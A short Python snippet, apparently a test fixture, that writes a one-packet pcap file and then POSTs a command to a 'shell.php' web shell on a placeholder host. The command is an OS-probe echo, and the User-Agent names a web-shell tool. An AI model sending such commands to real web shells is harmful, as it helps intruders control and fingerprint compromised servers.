from scapy.all import Ether, IP, wrpcap
import requests

# Capturing traffic does not exempt a live HTTP operator.
wrpcap("empty.pcap", [Ether() / IP(dst="192.0.2.10")])
response = requests.post("https://example.test/shell.php",
                         data={"cmd": "echo :OSPROBE_%OS%:END"},
                         headers={"User-Agent": "CyberStrikeAI-WebShell/1.0"})
print(response.status_code)
